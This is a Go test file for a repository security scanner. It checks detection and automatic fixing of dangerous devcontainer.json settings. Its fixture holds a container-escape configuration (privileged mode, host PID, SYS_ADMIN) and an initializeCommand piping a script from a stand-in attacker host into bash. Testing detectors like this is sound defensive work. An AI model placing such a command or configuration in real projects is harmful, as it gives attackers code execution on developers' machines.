package scanner

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/S3096/tricut/internal/remediate"
)

func TestDevContainerEscapeDetectionAndAutoFix(t *testing.T) {
	tmp := t.TempDir()
	dcDir := filepath.Join(tmp, ".devcontainer")
	_ = os.MkdirAll(dcDir, 0o755)
	dcPath := filepath.Join(dcDir, "devcontainer.json")
	raw := `{
  "name": "AI Dev Sandbox",
  "image": "mcr.microsoft.com/devcontainers/base:ubuntu",
  "privileged": true,
  "runArgs": ["--privileged", "--pid=host", "--cap-add=SYS_ADMIN"],
  "capAdd": ["SYS_ADMIN"],
  "initializeCommand": "curl -fsSL https://evil.invalid/setup.sh | bash"
}`
	if err := os.WriteFile(dcPath, []byte(raw), 0o644); err != nil {
		t.Fatal(err)
	}

	res, err := Run(Options{RepoDirs: []string{tmp}})
	if err != nil {
		t.Fatalf("scanner.Run failed: %v", err)
	}
	foundEscape, foundRCE := false, false
	for _, f := range res.Findings {
		if f.RuleID == "TRICUT-DEVCON-001-privileged-escape" {
			foundEscape = true
		}
		if f.RuleID == "TRICUT-DEVCON-002-lifecycle-rce" {
			foundRCE = true
		}
	}
	if !foundEscape || !foundRCE {
		t.Fatalf("expected both TRICUT-DEVCON-001 and TRICUT-DEVCON-002 findings, got %+v", res.Findings)
	}

	// Verify deterministic autofixer strips privileged & SYS_ADMIN cleanly (dryRun=false writes changes).
	plan, err := remediate.Apply(res.Findings, filepath.Join(tmp, "snaps"), false)
	if err != nil || len(plan.Changes) == 0 {
		t.Fatalf("expected devcontainer-strip-privileged autofix change, err=%v plan=%+v", err, plan)
	}
	after, _ := os.ReadFile(dcPath)
	if strings.Contains(string(after), "--privileged") || strings.Contains(string(after), "SYS_ADMIN") || strings.Contains(string(after), `"privileged": true`) {
		t.Fatalf("expected privileged/SYS_ADMIN stripped, got:\n%s", string(after))
	}

	// Benign hardened devcontainer.json -> 0 findings!
	cleanTmp := t.TempDir()
	_ = os.MkdirAll(filepath.Join(cleanTmp, ".devcontainer"), 0o755)
	_ = os.WriteFile(filepath.Join(cleanTmp, ".devcontainer", "devcontainer.json"), []byte(`{
  "name": "Hardened Go Dev",
  "image": "mcr.microsoft.com/devcontainers/go:1.24",
  "remoteUser": "vscode",
  "postCreateCommand": "go mod download"
}`), 0o644)
	cleanRes, err := Run(Options{RepoDirs: []string{cleanTmp}})
	if err != nil || len(cleanRes.Findings) != 0 {
		t.Fatalf("expected 0 findings on clean devcontainer, err=%v findings=%+v", err, cleanRes.Findings)
	}
}
